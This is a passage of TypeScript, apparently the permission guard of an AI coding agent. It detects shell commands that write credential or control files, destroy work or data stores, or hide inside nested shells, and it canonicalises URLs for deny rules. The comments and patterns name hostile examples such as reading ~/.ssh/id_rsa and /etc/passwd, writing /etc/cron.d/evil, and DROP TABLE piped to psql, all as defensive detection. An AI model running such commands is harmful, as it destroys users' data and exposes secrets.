 * (see isSensitivePath): an output redirection into one (`> .env`, `>>.env`,
 * `&> .env`), a file-writing command naming one (`cp .env.example .env`, `tee .env`,
 * `rm .env`, `dd of=.env`), or an in-place edit of one (`sed -i … .env`). Reading
 * (`cat .env`, `source .env`) doesn't count. Like {@link shellReferencesExternalPath}
 * it is a static tripwire: a path built from variables or substitutions isn't seen.
 */
export function shellWritesSensitivePath(command: string): boolean {
  return shellWritesPathMatching(command, isSensitivePath)
}

/**
 * Whether a `run_shell` command writes to, or removes, an in-project control file
 * (see isProtectedControlPath: `.houston/`, `.vscode/`, `.envrc`, `.husky/`, CI
 * workflows, …) the same ways {@link shellWritesSensitivePath} reads for credential
 * files (`echo x > .envrc`, `cp evil.json .vscode/tasks.json`, `sed -i … .husky/pre-commit`).
 * Paths are resolved against the first root, as the command's working directory is.
 * The same static tripwire: a command that first `cd`s into one of those folders, or
 * builds the path from variables, isn't seen.
 */
export function shellWritesProtectedPath(command: string, roots: string[]): boolean {
  return shellWritesPathMatching(command, (p) => isProtectedControlPath(p, roots))
}

/**
 * Whether a `run_shell` command writes a path `hit` accepts, read the way the
 * `shellWrites…Path` tripwires read it (redirections, file-writing commands, in-place
 * edits). The git guard uses it to tell which control files a command the user
 * approved as a protected write named (see reviewGitChanges' `approvedFile`).
 */
export function shellWritesPathWhere(command: string, hit: (path: string) => boolean): boolean {
  return shellWritesPathMatching(command, hit)
}

/** The shared reading behind the two `shellWrites…Path` tripwires: does a write name a path `hit` flags? */
function shellWritesPathMatching(command: string, hit: (path: string) => boolean): boolean {
  for (const segment of splitShellCommand(command)) {
    // Bash's words (`\.env` and `".e"nv` are `.env`) and the plain ones (a Windows
    // path keeps its backslashes): either reading naming a credential file flags it.
    for (const tokens of [tokenizeShellCommand(segment), plainShellWords(segment)]) {
      for (let i = 0; i < tokens.length; i++) {
        const token = tokens[i]!
        // Output redirection, spaced (`> .env`) or glued (`>.env`, `2>>.env`). `>&2` is a
        // descriptor duplication, not a file.
        if (/^\d*(?:>>|>\||&>>|&>|>)$/.test(token)) {
          const target = tokens[i + 1]
          if (target !== undefined && hit(stripSurroundingQuotes(target))) return true
          continue
        }
        const glued = /^\d*(?:>>|>\||&>>|&>|>)([^&].*)$/.exec(token)
        if (glued && hit(stripSurroundingQuotes(glued[1]!))) return true
      }
      // The command word: past `FOO=bar` assignments and prefixes like `sudo`.
      let c = 0
      while (
        c < tokens.length &&
        (/^[A-Za-z_][A-Za-z0-9_]*=/.test(tokens[c]!) || COMMAND_PREFIXES.has(tokens[c]!))
      ) {
        c++
      }
      const word = tokens[c]
      if (word === undefined) continue
      const cmd = word.slice(word.lastIndexOf('/') + 1)
      const args = tokens.slice(c + 1)
      const namesSensitive = (): boolean =>
        args.some((a) => {
          if (a.startsWith('-')) return false
          // `dd of=.env`, `--target=.env`: the path may follow an `=`.
          const eq = a.indexOf('=')
          return hit(a) || (eq >= 0 && hit(a.slice(eq + 1)))
        })
      if (FILE_WRITING_COMMANDS.has(cmd) && namesSensitive()) return true
      if (
        IN_PLACE_EDITORS.has(cmd) &&
        args.some((a) => /^-[A-Za-z]*i/.test(a) || a.startsWith('--in-place')) &&
        namesSensitive()
      ) {
        return true
      }
    }
  }
  return false
}

/**
 * Programs that run another command given in their arguments (`sudo git …`, `xargs rm
 * -rf`, `timeout 60 git clean -fdx`). Their own options and values sit in front of that
 * command, so {@link wordsDiscardWork} looks for a known discarding program after them.
 */
const RUNS_A_COMMAND = new Set([
  ...COMMAND_PREFIXES,
  'xargs',
  'timeout',
  'doas',
  'stdbuf',
  'ionice',
  'caffeinate',
  // Package and environment runners: `npx prisma migrate reset`, `bundle exec rails
  // db:drop`, `poetry run python manage.py flush`.
  'npx',
  'pnpx',
  'bunx',
  'npm',
  'pnpm',
  'yarn',
  'bun',
  'bundle',
  'poetry',
  'uv',
  'pipenv',
  'pdm',
  'dotenv'
])

/**
 * Tools that empty or drop a data store, or tear down infrastructure, given these
 * arguments (see {@link dataStoreDiscards}). What they destroy lives outside the project
 * (a database server's files, a Docker volume, a cloud account), so neither the sandbox
 * nor a checkpoint can bring it back. A database client runs whatever SQL it's handed,
 * so for those the test is the statement text in its arguments.
 */
const DATA_DISCARDS: Record<string, (args: string[]) => boolean> = {
  prisma: (a) =>
    (a[0] === 'migrate' && a[1] === 'reset') ||
    (a[0] === 'db' && a[1] === 'push' && a.some((w) => w === '--force-reset' || w === '--accept-data-loss')),
  rails: (a) => a.some((w) => RAILS_DATA_TASKS.has(w)),
  rake: (a) => a.some((w) => RAILS_DATA_TASKS.has(w)),
  'manage.py': (a) => djangoDiscards(a),
  'django-admin': (a) => djangoDiscards(a),
  python: (a) => a[0] !== undefined && lastSegment(a[0]) === 'manage.py' && djangoDiscards(a.slice(1)),
  python3: (a) => a[0] !== undefined && lastSegment(a[0]) === 'manage.py' && djangoDiscards(a.slice(1)),
  artisan: (a) => ARTISAN_DATA_COMMANDS.has(a[0] ?? ''),
  php: (a) => a[0] !== undefined && lastSegment(a[0]) === 'artisan' && ARTISAN_DATA_COMMANDS.has(a[1] ?? ''),
  mix: (a) => a[0] === 'ecto.drop' || a[0] === 'ecto.reset',
  sequelize: (a) => a[0] === 'db:drop' || a[0] === 'db:migrate:undo:all',
  'sequelize-cli': (a) => a[0] === 'db:drop' || a[0] === 'db:migrate:undo:all',
  typeorm: (a) => a[0] === 'schema:drop',
  knex: (a) => a[0] === 'migrate:rollback' && a.includes('--all'),
  supabase: (a) => a[0] === 'db' && a[1] === 'reset',
  dotnet: (a) => a[0] === 'ef' && a[1] === 'database' && a[2] === 'drop',
  dropdb: () => true,
  psql: (a) => a.some((w) => DESTRUCTIVE_SQL.test(w)),
  mysql: (a) => a.some((w) => DESTRUCTIVE_SQL.test(w)),
  mariadb: (a) => a.some((w) => DESTRUCTIVE_SQL.test(w)),
  sqlite3: (a) => a.some((w) => DESTRUCTIVE_SQL.test(w)),
  sqlcmd: (a) => a.some((w) => DESTRUCTIVE_SQL.test(w)),
  mongosh: (a) => a.some((w) => DESTRUCTIVE_MONGO.test(w)),
  mongo: (a) => a.some((w) => DESTRUCTIVE_MONGO.test(w)),
  'redis-cli': (a) => a.some((w) => /^flush(?:all|db)$/i.test(w)),
  docker: (a) => dockerDiscards(a),
  podman: (a) => dockerDiscards(a),
  'docker-compose': (a) => composeDownVolumes(a),
  'podman-compose': (a) => composeDownVolumes(a),
  terraform: (a) => a[0] === 'destroy' || (a[0] === 'apply' && a.some((w) => w === '-destroy' || w === '--destroy')),
  tofu: (a) => a[0] === 'destroy' || (a[0] === 'apply' && a.some((w) => w === '-destroy' || w === '--destroy')),
  kubectl: (a) =>
    a[0] === 'delete' &&
    a.slice(1).some((w) => KUBE_DATA_RESOURCES.has(w.split('/')[0]!.toLowerCase()) || w === '--all' || w === '-A' || w === '--all-namespaces')
}

/** Rails/rake tasks that drop a database or reload its schema over the data in it. */
const RAILS_DATA_TASKS = new Set([
  'db:drop',
  'db:drop:all',
  'db:reset',
  'db:purge',
  'db:purge:all',
  'db:migrate:reset',
  'db:schema:load',
  'db:structure:load',
  'db:setup',
  'db:seed:replant',
  'db:truncate_all'
])

/** Laravel `artisan` commands that drop or empty every table. */
const ARTISAN_DATA_COMMANDS = new Set(['migrate:fresh', 'migrate:reset', 'migrate:refresh', 'db:wipe'])

/** Kubernetes resources whose deletion loses data or everything in a namespace. */
const KUBE_DATA_RESOURCES = new Set([
  'namespace',
  'namespaces',
  'ns',
  'pvc',
  'persistentvolumeclaim',
  'persistentvolumeclaims',
  'pv',
  'persistentvolume',
  'persistentvolumes'
])

/**
 * SQL that drops or empties a database object: `DROP DATABASE|SCHEMA|TABLE`, `TRUNCATE
 * [TABLE] name` (not MySQL's numeric `TRUNCATE(x, d)`), and a `DELETE FROM` with no
 * `WHERE` before the statement ends.
 */
const DESTRUCTIVE_SQL =
  /\bdrop\s+(?:database|schema|table|owned)\b|\btruncate\s+(?:table\s+)?(?:only\s+)?[A-Za-z_"`[]|\bdelete\s+from\s+[\w."`[\]]+\s*(?:;|$)/i

/** mongosh/mongo `--eval` code that drops a database or collection or deletes every document. */
const DESTRUCTIVE_MONGO = /\.drop(?:Database)?\s*\(|\.deleteMany\s*\(\s*\{\s*\}\s*\)|\.remove\s*\(\s*\{\s*\}\s*\)/

/** The last path segment of a word (`bin/rails` is `rails`). */
function lastSegment(word: string): string {
  return word.slice(word.lastIndexOf('/') + 1)
}

/** Django management commands that empty or unmigrate the database. */
function djangoDiscards(args: string[]): boolean {
  const sub = args[0]
  if (sub === 'flush' || sub === 'reset_db') return true
  // `migrate app zero` unapplies every migration of the app, dropping its tables.
  return sub === 'migrate' && args.slice(1).includes('zero')
}

/** `docker`/`podman` with these arguments removes a volume or the volumes of a stack. */
function dockerDiscards(args: string[]): boolean {
  const [sub, action] = args
  if (sub === 'volume') return action === 'rm' || action === 'remove' || action === 'prune'
  if (sub === 'system' && action === 'prune') return args.includes('--volumes')
  if (sub === 'compose') return composeDownVolumes(args.slice(1))
  return false
}

/** `compose down` that also removes the stack's named volumes. */
function composeDownVolumes(args: string[]): boolean {
  const down = args.indexOf('down')
  return down >= 0 && args.slice(down + 1).some((w) => w === '-v' || w === '--volumes' || /^-[A-Za-z]*v[A-Za-z]*$/.test(w))
}

/**
 * Whether one command empties or drops a data store or tears down infrastructure (see
 * {@link DATA_DISCARDS}).
 */
function dataStoreDiscards(program: string, args: string[]): boolean {
  const test = Object.hasOwn(DATA_DISCARDS, program) ? DATA_DISCARDS[program] : undefined
  return test !== undefined && test(args)
}

/** Programs {@link wordsDiscardWork} knows can throw away work in the project or its data. */
const DISCARDING_PROGRAMS = new Set(['git', 'rm', 'find', 'shred', ...Object.keys(DATA_DISCARDS)])

/** Shell keywords that can sit in front of a command word (`then git reset --hard`). */
const LEADING_KEYWORDS = new Set(['if', 'then', 'else', 'elif', 'do', 'while', 'until', '!', '{', '(', 'time'])

/**
 * Directories a clean rebuild or reinstall recreates, which `rm -r` may remove without
 * asking. The unambiguous names count at any depth (`packages/app/node_modules`); the
 * generic ones (`build`, `dist`, …) only at the top of the project, since a nested
 * `src/build` is as likely to be source as output.
 */
const REGENERATED_ANYWHERE = new Set([
  'node_modules',
  '__pycache__',
  '.pytest_cache',
  '.mypy_cache',
  '.ruff_cache',
  '.next',
  '.nuxt',
  '.turbo',
  '.parcel-cache'
])
const REGENERATED_AT_TOP = new Set(['dist', 'build', 'out', 'target', 'coverage', '.cache'])

/** Whether `rm -r` of `operand` only removes a directory a rebuild recreates. */
function isRegeneratedDir(operand: string): boolean {
  // A glob, variable, brace, or tilde could expand to anything.
  if (/[*?[\]{}$~`]/.test(operand)) return false
  let p = operand
  while (p.startsWith('./')) p = p.slice(2)
  p = p.replace(/\/+$/, '')
  if (p === '' || p.startsWith('/') || p.startsWith('-')) return false
  const segments = p.split('/')
  if (segments.some((seg) => seg === '' || seg === '.' || seg === '..')) return false
  const last = segments[segments.length - 1]!
  return REGENERATED_ANYWHERE.has(last) || (segments.length === 1 && REGENERATED_AT_TOP.has(last))
}

/** A short option cluster (`-fdx`) or the long form, for flag `letter` / `long`. */
function hasFlag(args: string[], letter: string, long?: string): boolean {
  return args.some(
    (a) => (long !== undefined && (a === long || a.startsWith(`${long}=`))) || (/^-[A-Za-z]+$/.test(a) && a.includes(letter))
  )
}

/**
 * Whether `rm` with these arguments deletes a directory tree that isn't build output.
 * A recursive `rm` with no operands counts: under `xargs` its paths arrive on stdin,
 * unseen, and on its own it removes nothing, so asking costs nothing.
 */
function rmDiscardsWork(args: string[]): boolean {
  let recursive = false
  let endOfOptions = false
  const operands: string[] = []
  for (const a of args) {
    if (!endOfOptions && a === '--') endOfOptions = true
    else if (!endOfOptions && a.startsWith('--')) recursive ||= a === '--recursive'
    else if (!endOfOptions && /^-[A-Za-z]+$/.test(a)) recursive ||= /[rR]/.test(a)
    else operands.push(a)
  }
  return recursive && (operands.length === 0 || operands.some((op) => !isRegeneratedDir(op)))
}

/** Whether `find` with these arguments deletes what it finds (`-delete`, `-exec rm`). */
function findDiscardsWork(args: string[]): boolean {
  return args.some((a, i) => {
    if (a === '-delete') return true
    if (!['-exec', '-execdir', '-ok', '-okdir'].includes(a)) return false
    const program = args[i + 1]
    return program !== undefined && ['rm', 'shred'].includes(program.slice(program.lastIndexOf('/') + 1))
  })
}

/** `git checkout` options that take the next word as their value (a branch name). */
const CHECKOUT_VALUE_OPTIONS = new Set(['-b', '-B', '--orphan'])

/**
 * Whether `git checkout` with these arguments overwrites files in the working tree
 * from the index or a commit, throwing away their uncommitted changes: a `--` or `.`
 * pathspec, a forced checkout, a pathspec file, a tree-ish followed by paths (two or
 * more operands, `git checkout HEAD src`), or a lone operand that is a path rather
 * than a branch (a glob, or a name `pathExists` finds in the workspace; `git checkout
 * src` restores `src`). A lone branch name (`git checkout main`) switches branches,
 * which git refuses to do over uncommitted changes it would lose.
 */
function checkoutDiscardsWork(args: string[], pathExists?: (p: string) => boolean): boolean {
  if (args.includes('--') || args.includes('.') || hasFlag(args, 'f', '--force')) return true
  if (args.some((a) => a.startsWith('--pathspec-from-file'))) return true
  const operands: string[] = []
  for (let k = 0; k < args.length; k++) {
    const a = args[k]!
    if (a.startsWith('-')) {
      if (CHECKOUT_VALUE_OPTIONS.has(a)) k++
      continue
    }
    operands.push(a)
  }
  if (operands.length >= 2) return true
  const [only] = operands
  return only !== undefined && (/[*?[]/.test(only) || pathExists?.(only) === true)
}

/**
 * Whether a `git` invocation (the words after `git`) discards uncommitted work, deletes
 * a branch or stash, or rewrites a remote or history in a way the reflog can't undo for
 * the user: `reset --hard`, a forced `clean`, a `checkout` of paths (see
 * {@link checkoutDiscardsWork}), `restore` of the working tree, a forced `switch`,
 * `stash drop`/`clear`, `branch -D`, a deleting or scripted `update-ref` (`-d`,
 * `--stdin`), a forced or deleting `push`, `filter-branch`/`filter-repo`, `reflog
 * expire`/`delete`, a forced `worktree remove`, and a forced `rm`.
 */
function gitDiscardsWork(words: string[], pathExists?: (p: string) => boolean): boolean {
  let i = 0
  // Global options before the subcommand; these four take their value as the next word.
  while (i < words.length && words[i]!.startsWith('-')) {
    i += ['-C', '-c', '--git-dir', '--work-tree', '--namespace'].includes(words[i]!) ? 2 : 1
  }
  const sub = words[i]
  const args = words.slice(i + 1)
  switch (sub) {
    case 'reset':
      return args.includes('--hard')
    case 'clean':
      return hasFlag(args, 'f', '--force') && !hasFlag(args, 'n', '--dry-run')
    case 'checkout':
      return checkoutDiscardsWork(args, pathExists)
    case 'update-ref':
      return hasFlag(args, 'd') || args.includes('--stdin')
    case 'restore': {
      const staged = hasFlag(args, 'S', '--staged')
      const worktree = hasFlag(args, 'W', '--worktree')
      return !staged || worktree
    }
    case 'switch':
      return hasFlag(args, 'f', '--force') || args.includes('--discard-changes')
    case 'stash':
      return args[0] === 'drop' || args[0] === 'clear'
    case 'branch':
      return hasFlag(args, 'D') || (hasFlag(args, 'd', '--delete') && hasFlag(args, 'f', '--force'))
    case 'push':
      return (
        hasFlag(args, 'f', '--force') ||
        hasFlag(args, 'd', '--delete') ||
        args.some(
          (a) =>
            a.startsWith('--force-with-lease') ||
            a.startsWith('--force-if-includes') ||
            a === '--mirror' ||
            a === '--prune' ||
            (!a.startsWith('-') && (a.startsWith('+') || a.startsWith(':')))
        )
      )
    case 'filter-branch':
    case 'filter-repo':
      return true
    case 'reflog':
      return args[0] === 'expire' || args[0] === 'delete'
    case 'worktree':
      return args[0] === 'remove' && hasFlag(args.slice(1), 'f', '--force')
    case 'rm':
      return hasFlag(args, 'f', '--force')
    default:
      return false
  }
}

/**
 * Whether one simple command (its words as bash builds them) discards work. `pathExists`
 * says whether a name is a path in the workspace (see {@link shellDiscardsWork}).
 */
function wordsDiscardWork(words: string[], pathExists?: (p: string) => boolean): boolean {
  let i = 0
  while (
    i < words.length &&
    (LEADING_KEYWORDS.has(words[i]!) || /^[A-Za-z_][A-Za-z0-9_]*=/.test(words[i]!))
  ) {
    i++
  }
  const word = words[i]
  if (word === undefined) return false
  const program = word.slice(word.lastIndexOf('/') + 1)
  if (RUNS_A_COMMAND.has(program)) {
    // The wrapped command starts at some later word; try each known discarding program.
    for (let k = i + 1; k < words.length; k++) {
      const w = words[k]!
      if (DISCARDING_PROGRAMS.has(w.slice(w.lastIndexOf('/') + 1)) && wordsDiscardWork(words.slice(k), pathExists)) {
        return true
      }
    }
    return false
  }
  const args = words.slice(i + 1)
  switch (program) {
    case 'git':
      return gitDiscardsWork(args, pathExists)
    case 'rm':
      return rmDiscardsWork(args)
    case 'find':
      return findDiscardsWork(args)
    case 'shred':
      return true
    default:
      return dataStoreDiscards(program, args)
  }
}

/** {@link shellDiscardsWork} for a command string nested `depth` shells deep. */
function commandDiscardsWork(command: string, depth: number, pathExists?: (p: string) => boolean): boolean {
  // Too deep to read: over-flagging only asks.
  const commands = depth <= MAX_NESTED_SHELL_DEPTH ? shellRunCommands(command) : null
  if (commands === null) return true
  for (const words of commands) {
    if (wordsDiscardWork(words, pathExists)) return true
    const nested = nestedCommandString(words)
    if (nested !== null && commandDiscardsWork(nested, depth + 1, pathExists)) return true
  }
  return false
}

/**
 * Whether a `run_shell` command can throw away work no checkpoint brings back:
 * uncommitted changes (`git reset --hard`, `git clean -f`, `git checkout -- .`,
 * `git restore`), a tree (`rm -r` of anything but build output and dependencies,
 * `find … -delete`), a branch or stash, a remote's history (forced or deleting push),
 * or data outside the project ({@link DATA_DISCARDS}: database drops, Docker volumes,
 * `terraform destroy`). These ask in every mode: the sandbox confines to the project,
 * which is what they destroy, and shell effects aren't checkpointed.
 *
 * Words are read as bash builds them, inside substitutions and `bash -c`/`eval`
 * strings, with line continuations both joined and as written, so quoting or splitting
 * can't hide one. A static tripwire: a command built from variables isn't seen.
 *
 * `pathExists` tells a `git checkout <path>` (drops changes) from a branch switch.
 */
export function shellDiscardsWork(command: string, pathExists?: (p: string) => boolean): boolean {
  if (commandDiscardsWork(command, 0, pathExists) || statementFedToClient(command)) return true
  const joined = joinLineContinuations(command)
  return joined !== command && commandDiscardsWork(joined, 0, pathExists)
}

/** A database client reading its statements from a pipe or a here-document. */
const CLIENT_FED_BY_PIPE = /\|\s*(?:\S*\/)?(?:psql|mysql|mariadb|sqlite3|sqlcmd|mongosh|mongo|redis-cli)\b/
const CLIENT_FED_BY_HEREDOC = /(?:^|[\s;&|(])(?:\S*\/)?(?:psql|mysql|mariadb|sqlite3|sqlcmd|mongosh|mongo|redis-cli)\b[^\n]*<</m

/**
 * Whether destructive statements reach a database client through its standard input
 * (`echo "DROP TABLE users" | psql`, `psql <<SQL … SQL`, `echo flushall | redis-cli`),
 * where they never appear among the client's own words. Reads the raw command text, so
 * a here-document body counts here even though it never runs as a command.
 */
function statementFedToClient(command: string): boolean {
  if (!CLIENT_FED_BY_PIPE.test(command) && !CLIENT_FED_BY_HEREDOC.test(command)) return false
  return DESTRUCTIVE_SQL.test(command) || DESTRUCTIVE_MONGO.test(command) || /\bflush(?:all|db)\b/i.test(command)
}

/**
 * Whether a tool call creates, overwrites, or removes a credential / secret file: a
 * write tool targeting one (see writesSensitivePath) or a `run_shell` command that
 * writes one (see {@link shellWritesSensitivePath}). The one definition shared by the
 * main loop's approval gate and the subagent gate, so neither can judge benign a
 * call the other would have prompted for.
 */
export function isSensitiveWrite(
  kind: ToolKind,
  toolName: string,
  args: Record<string, unknown>,
  roots: string[]
): boolean {
  if (kind === 'write') return writesSensitivePath(toolName, args, roots)
  return (
    kind === 'shell' &&
    toolName === 'run_shell' &&
    typeof args.command === 'string' &&
    shellWritesSensitivePath(args.command)
  )
}

/**
 * Whether a write tool or `run_shell` command changes an in-project control file (see
 * isProtectedControlPath), which asks in every mode (see decideApproval). Shared by the
 * main loop's gate, the subagent gate, and a subagent with no gate.
 */
export function isProtectedWrite(
  kind: ToolKind,
  toolName: string,
  args: Record<string, unknown>,
  roots: string[]
): boolean {
  if (kind === 'write') return writesProtectedPath(toolName, args, roots)
  return (
    kind === 'shell' &&
    toolName === 'run_shell' &&
    typeof args.command === 'string' &&
    shellWritesProtectedPath(args.command, roots)
  )
}

/**
 * Whether one token of a command names a path outside the `roots`, read as written and
 * with each `${x:-word}`-style default in place (see {@link parameterDefaultWords}).
 */
function tokenNamesPath(token: string, test: SegmentTest): boolean {
  const defaults = parameterDefaultWords(token)
  if (defaults === null) return true // too many to read: over-flagging only asks
  return wordNamesPath(token, test) || defaults.some((word) => wordNamesPath(word, test))
}

/** A word that bash reads as an assignment, so a `~` after a `:` in its value expands. */
const ASSIGNMENT_RE = /^[A-Za-z_]\w*(?:\[[^\]]*\])?\+?=/

/**
 * Whether one word of a command names a path `test` flags: the word itself, a
 * redirection target glued to it, the value after an `=`, or a value glued to an option.
 */
function wordNamesPath(token: string, test: SegmentTest): boolean {
  if (test(token)) return true
  // A redirection glued to its target (`>/etc/cron.d/evil`, `<~/.ssh/id_rsa`,
  // `2>/abs/log`) keeps the operator inside the token; peel it so the path is seen.
  const redir = stripRedirection(token)
  if (redir !== null && test(redir)) return true
  // `KEY=value` / `--flag=value`: the path may sit after the first `=`, and in an
  // assignment bash also expands a `~` after each `:` (`PATH=$PATH:~/.local/bin`).
  const eq = token.indexOf('=')
  if (eq >= 0 && test(token.slice(eq + 1))) return true
  if (eq >= 0 && ASSIGNMENT_RE.test(token)) {
    const parts = token.slice(eq + 1).split(':')
    if (parts.some((part, k) => k > 0 && part.startsWith('~') && test(part))) return true
  }
  // A value glued to a one-letter option (`grep -f/etc/passwd`, `git -C/etc`, `gcc
  // -I../include`, `-f$HOME/x`); `-Isrc/include` is the relative `src/include`. A lone
  // `/` is a delimiter there (`cut -d/`, `awk -F/`), not the root, and a `~` is literal
  // (bash expands one only at the start of a word).
  if (/^-[A-Za-z][/.$]/.test(token) && token.slice(2) !== '/' && test(token.slice(2))) {
    return true
  }
  return false
}

/**
 * The start of a `${...}` expansion that can stand for a word of its own: an optional
 * `!` or `#`, then the parameter (a name, a number, or a special one such as `@` or
 * `-`). An array subscript may follow it; then {@link PARAM_DEFAULT_OP_RE}.
 */
const PARAM_NAME_RE = /[!#]?(?:[A-Za-z_]\w*|\d+|[@*#?$!0-])/y

/** The operators that make `${x<op>word}` stand for its word: `:-`, `-`, `:=`, `=`, `:?`, `?`, `:+`, `+`. */
const PARAM_DEFAULT_OP_RE = /:?[-=?+]/y

/** Cap on the `~` defaults {@link parameterDefaultWords} returns on their own; more is flagged. */
const MAX_TILDE_DEFAULTS = 16

/**
 * The token read with each `${x:-word}`-style expansion (see {@link PARAM_DEFAULT_OP_RE})
 * replaced by its word, as bash reads it when `x` is unset (set, for `:+` and `+`):
 * `${x:-/etc/passwd}` reads `/etc/passwd`, and `${D:-~/.ssh}/id_rsa` reads
 * `~/.ssh/id_rsa`. bash tilde-expands a default that starts with `~` wherever it sits,
 * so one past the token's start is also returned on its own (`-f${F:-~/.netrc}` yields
 * `~/.netrc`). Other expansions (`${#x}`, `${x%/*}`) are kept as written, `$$` is the
 * PID (`$${x:-y}` opens nothing), a `}` closes the innermost `${` (bash pairs no bare
 * `{`), and an unclosed `${` runs to the end of the token.
 *
 * Empty when the token holds no such expansion; null when more than
 * {@link MAX_TILDE_DEFAULTS} defaults would be returned on their own.
 */
function parameterDefaultWords(token: string): string[] | null {
  if (!token.includes('${')) return []
  let out = ''
  let from = 0 // the start of the token text not yet copied to `out`
  let found = false
  const tildeWords: string[] = []
  // Per open `${`: false when it is kept as written; else the index in `out` where its
  // word starts, or -1 when that word is not returned on its own.
  const open: (number | false)[] = []
  // The first `]` at or after the last subscript looked at (token.length when none), so
  // a run of unclosed subscripts searches the token once.
  let bracket = -1
  const takeTildeWord = (start: number | false): boolean => {
    if (start === false || start < 0) return true
    if (tildeWords.length >= MAX_TILDE_DEFAULTS) return false
    tildeWords.push(out.slice(start))
    return true
  }
  for (let i = 0; i < token.length; ) {
    if (token[i] === '$' && token[i + 1] === '$') {
      i += 2
    } else if (token[i] === '$' && token[i + 1] === '{') {
      out += token.slice(from, i)
      PARAM_NAME_RE.lastIndex = i + 2
      let at = PARAM_NAME_RE.test(token) ? PARAM_NAME_RE.lastIndex : -1
      if (at !== -1 && token[at] === '[') {
        if (bracket < at) {
          bracket = token.indexOf(']', at)
          if (bracket === -1) bracket = token.length
        }
        at = bracket + 1
      }
      PARAM_DEFAULT_OP_RE.lastIndex = at
      if (at !== -1 && PARAM_DEFAULT_OP_RE.test(token)) {
        found = true
        i = PARAM_DEFAULT_OP_RE.lastIndex
        open.push(token[i] === '~' && out.length > 0 ? out.length : -1)
      } else {
        out += '${'
        i += 2
        open.push(false)
      }
      from = i
    } else if (token[i] === '}' && open.length) {
      out += token.slice(from, i)
      const start = open.pop()!
      if (start === false) out += '}'
      else if (!takeTildeWord(start)) return null
      i += 1
      from = i
    } else {
      i += 1
    }
  }
  out += token.slice(from)
  for (const start of open) if (!takeTildeWord(start)) return null
  return found ? [out, ...tildeWords] : []
}

/** Shells, and `su`, whose `-c` hands them the command string in the next word. */
const SHELL_PROGRAMS = new Set(['sh', 'bash', 'zsh', 'dash', 'ksh', 'mksh', 'ash', 'fish', 'su'])

/** Programs that join the words after them into one command string and run it. */
const JOINED_COMMAND_PROGRAMS = new Set(['eval', 'ssh', 'watch'])

/**
 * Cap on command strings nested in command strings (`bash -c "eval '...'"`). Each level
 * rereads the text once, so this bounds the work; a deeper command is flagged.
 */
const MAX_NESTED_SHELL_DEPTH = 8

/**
 * The command string a simple command hands to a shell to run, or null: the word after
 * a `-c` given to a shell (`bash -lc "cat /etc/passwd"`, `sudo sh -c '...'`), or the
 * words after `eval`, `ssh`, or `watch`, joined with spaces as they join them (`ssh
 * host 'cat ~/.ssh/id_rsa'`; an ssh option or destination in the join reads as it did
 * on its own).
 * Only the first such program in `words` counts, so `eval eval ...` can't multiply the
 * work. Any other quoted word stays a word: `git commit -m "fix /etc handling"` is not
 * read as a command.
 */
function nestedCommandString(words: string[]): string | null {
  for (const [i, word] of words.entries()) {
    const program = word.slice(word.lastIndexOf('/') + 1)
    if (JOINED_COMMAND_PROGRAMS.has(program)) return words.slice(i + 1).join(' ')
    if (SHELL_PROGRAMS.has(program)) {
      const c = words.findIndex((w, k) => k > i && /^-[A-Za-z]*c[A-Za-z]*$/.test(w))
      return c === -1 ? null : (words[c + 1] ?? null)
    }
  }
  return null
}

/**
 * Validate untrusted JSON from a *tighten-only* settings source — the per-project
 * `.houston/settings.json` and the admin managed policy — into safe permission rules:
 * well-formed entries whose action is `deny` or `ask` only. `allow` rules (and any
 * other keys such as hooks/mcpServers) are dropped, so such a source can only ever
 * make the agent MORE cautious — it can never auto-approve an action or spawn a
 * process. Capped at `maxRules` as a DoS guard against a pathologically large file.
 * Pure + exported for testing.
 */
export function parseTightenOnlyRules(raw: unknown, maxRules: number): PermissionRule[] {
  const rules = (raw as { permissionRules?: unknown })?.permissionRules
  if (!Array.isArray(rules)) return []
  const out: PermissionRule[] = []
  for (const r of rules) {
    if (out.length >= maxRules) break
    if (typeof r !== 'object' || r === null) continue
    const { action, tool, match, exact } = r as Record<string, unknown>
    if (action !== 'deny' && action !== 'ask') continue // never honor `allow` (would loosen)
    if (typeof tool !== 'string' || typeof match !== 'string') continue
    out.push(exact === true ? { action, tool, match, exact } : { action, tool, match })
  }
  return out
}

function escapeRegExp(s: string): string {
  return s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&')
}

/**
 * Which flavour of subject a tool's permission pattern is matched against, so the
 * matcher can canonicalize both sides consistently before comparing:
 * - `shell`  — a command line (handled by {@link matchShellRule}, dequoted).
 * - `url`    — an http(s) URL; its authority is canonicalized (see {@link canonicalUrlAuthority}).
 * - `path`   — a filesystem path/glob; canonicalized + anchored to the roots.
 * - `opaque` — a free-form string (a search query, an MCP tool name); matched verbatim.
 */
function subjectKind(toolName: string): 'shell' | 'url' | 'path' | 'opaque' {
  if (toolName === 'run_shell') return 'shell'
  if (toolName === 'web_fetch') return 'url'
  // The MCP meta-tools' subjects are `mcp__<server>__<uri or name>` (see
  // permissionSubject), not paths: read as one, a `..` in the uri would climb out of
  // the server prefix and dodge a deny on the server.
  if (
    toolName === 'web_search' ||
    toolName.startsWith('mcp__') ||
    toolName === 'mcp_read_resource' ||
    toolName === 'mcp_get_prompt'
  ) {
    return 'opaque'
  }
  return 'path'
}

// The leading `scheme://authority` of a URL (authority = optional userinfo, host,
// optional :port — everything up to the first `/`, `?`, or `#`). Anchored, so only
// the leading authority is touched — a `*`-only pattern (no scheme) is left alone.
const URL_AUTHORITY_RE = /^([a-zA-Z][a-zA-Z0-9+.-]*):\/\/([^/?#]*)/

/** The port a scheme uses when a URL names none, which an explicit `:<port>` only restates. */
const DEFAULT_PORTS: Record<string, string> = { http: '80', https: '443', ws: '80', wss: '443', ftp: '21' }

/**
 * A URL's leading `scheme://authority` in one spelling per server, so a deny on
 * `https://blocked.example/*` can't be dodged by naming the same server another way:
 * scheme and host lowercased (both are case-insensitive, RFC 3986), the userinfo
 * dropped (`https://u@blocked.example/x` fetches from `blocked.example`), the scheme's
 * default port dropped (`:443` on https), and the host's trailing dots stripped
 * (`blocked.example.` is the same fully-qualified name). The path, query, and fragment
 * that follow stay as written (they are case-sensitive). Applied to subjects and
 * patterns alike; a pattern's `*` survives, so `https://*.example/*` still reads as a
 * glob.
 */
function canonicalUrlAuthority(s: string): string {
  return s.replace(URL_AUTHORITY_RE, (_m, scheme: string, authority: string) => {
    const lowerScheme = scheme.toLowerCase()
    let host = authority.slice(authority.lastIndexOf('@') + 1).toLowerCase()
    let port = ''
    // The last `:` outside an IPv6 literal's brackets starts the port.
    const portMatch = /:([^:\]]*)$/.exec(host)
    if (portMatch) {
      port = portMatch[1]
